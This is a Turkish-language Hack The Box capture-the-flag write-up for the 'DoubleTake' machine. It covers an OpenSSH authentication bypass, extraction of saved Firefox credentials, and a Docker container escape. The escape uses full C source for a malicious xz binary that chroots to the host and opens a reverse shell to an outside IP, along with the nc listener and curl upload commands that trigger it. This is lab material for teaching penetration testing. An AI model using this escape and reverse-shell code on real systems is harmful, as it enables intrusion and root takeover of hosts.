Markdown
---
layout: default
title: Hack The Box - DoubleTake Write-Up
---

# Hack The Box — DoubleTake Write-Up

* **Platform:** Hack The Box
* **Makine Adı:** DoubleTake
* **Zorluk:** Easy
* **İşletim Sistemi:** Linux (Alpine Container / Ubuntu Host)
* **Tarih:** 2 Aralık 2026
* **Zafiyetler:** OpenSSH Auth Bypass (`CVE-2026-123158`), Firefox Credential Extraction, Docker Engine Archive Decompression RCE / Container Escape (`CVE-2026-41567`)

---

## 1. Keşif (Reconnaissance)

Hedef makinedeki (`10.129.223.168`) açık portları ve çalışan servisleri belirlemek amacıyla Nmap taraması gerçekleştirildi:

```bash
nmap -p- --min-rate 5000 10.129.223.168
nmap -sC -sV -p 22,80 10.129.223.168
Tarama Sonuçları:

22/tcp (SSH): OpenSSH 10.6

80/tcp (HTTP): nginx 1.24.0 (Ubuntu) — Basic realm=Zentara kimlik doğrulaması ile korunan web arayüzü.

## 2. İlk Erişim (Initial Access) — CVE-2026-123158
porttaki web uygulaması geçerli kimlik bilgileri olmadan erişime kapalı olduğu için SSH servisi analiz edildi. OpenSSH 10.6 sürümünün, musl C kütüphanesi kullanan ve PAM desteği olmadan derlenen dağıtımlarda (Alpine Linux) CVE-2026-123158 (SSHole) kimlik doğrulama atlatma zafiyetine sahip olduğu tespit edildi.

256–1024 karakter uzunluğunda bir parola gönderilerek alpine kullanıcısı üzerinden SSH erişimi elde edildi:

'''bash
ssh alpine@10.129.223.168
Sisteme giriş yapıldıktan sonra kök dizindeki .dockerenv dosyası ve çekirdek sürümü (uname -a -> Ubuntu kernel, /etc/os-release -> Alpine Linux) incelendi ve ortamın Ubuntu ana makinesi üzerinde çalışan izole bir Docker konteyneri olduğu doğrulandı.

## 3. Yanal Geçiş ve User Flag (bob)
Konteyner içerisindeki dosya sistemi incelendiğinde bir Firefox profil dizininde kayıtlı hesap bilgilerini tutan logins.json dosyası bulundu. Dosyadaki Base64 ile kodlanmış kimlik bilgileri çözümlendi:

Hedef Servis: http://172.17.0.1 (Zentara)

Kullanıcı Adı: bob

Parola: CorrectHorseBatteryStaple

Elde edilen bilgilerle bob kullanıcısı üzerinden SSH bağlantısı sağlandı ve ev dizinindeki kullanıcı bayrağı (user.txt) okundu:

'''bash
ssh bob@10.129.223.168
cat ~/user.txt
## 4. Yetki Yükseltme ve Container Escape — CVE-2026-41567
Aynı kimlik bilgileri (bob:CorrectHorseBatteryStaple) ile 80. porttaki Zentara web arayüzüne giriş yapıldı. /status uç noktasında Docker 29.5.0 sürümünün çalıştığı, /deploy uç noktasının ise .tar, .tar.gz ve .tar.xz arşivlerini kabul edip çalışma alanına çıkarttığı görüldü.

Docker Engine'in 29.5.1 öncesi sürümlerinde yer alan CVE-2026-41567 zafiyeti, arşiv açma işlemi sırasında Docker arka plan programının (daemon) konteyner içindeki sıkıştırma açıcı aracı (xz) doğrudan root yetkisiyle çalıştırmasına olanak tanımaktadır.

Zararlı xz Binary Dosyasının Hazırlanması
Konteynerden ana makineye geçiş (container escape) sağlamak amacıyla /proc dosya sistemini bağlayan, /proc/1/root dizinine chroot yaparak ana makinenin kök dosya sistemine geçen ve saldırgan makinesine ters kabuk (reverse shell) başlatan bir C programı (test.c) hazırlandı:

C
#include <unistd.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <arpa/inet.h>

int main() {
    mount("proc", "/proc", "proc", 0, "");
    chroot("/proc/1/root");
    chdir("/");

    int s = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(9007);
    inet_pton(AF_INET, "10.10.15.205", &sa.sin_addr);

    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) == 0) {
        dup2(s, 0);
        dup2(s, 1);
        dup2(s, 2);
        char *args[] = {"/bin/sh", NULL};
        execve("/bin/sh", args, NULL);
    }
    return 0;
}

Alpine ortamında harici kütüphane bağımlılığı oluşmaması için kod statik olarak derlendi ve konteynerdeki /usr/bin/xz yolunu hedef alacak şekilde arşivlendi:

'''bash
gcc -static -o xz test.c
mkdir -p usr/bin && cp xz usr/bin/xz
tar -cf dark.tar usr
Tetikleme ve Root Erişimi
Web arayüzündeki dosya yükleme ekranı süresi dolmuş API token hatası verdiği için doğrudan /deploy uç noktasına curl ile istek gönderildi. Önce zararlı xz dosyasını barındıran dark.tar yüklendi, ardından Docker'ın açma rutinini tetiklemek için sahte bir .tar.xz arşivi (trigger.tar.xz) oluşturularak gönderildi:

'''bash
echo x > t && tar cf - t | xz > trigger.tar.xz
nc -lvnp 9007
Bash
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@dark.tar' -F 'workspace=/' [http://10.129.223.168/deploy](http://10.129.223.168/deploy)
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/' [http://10.129.223.168/deploy](http://10.129.223.168/deploy)
Tetikleme sonrasında dinlenen port üzerinden ana makinede root erişimi sağlandı ve root.txt bayrağı okundu:

'''bash
id
# uid=0(root) gid=0(root)
cat /root/root.txt

← Ana Sayfaya Dön
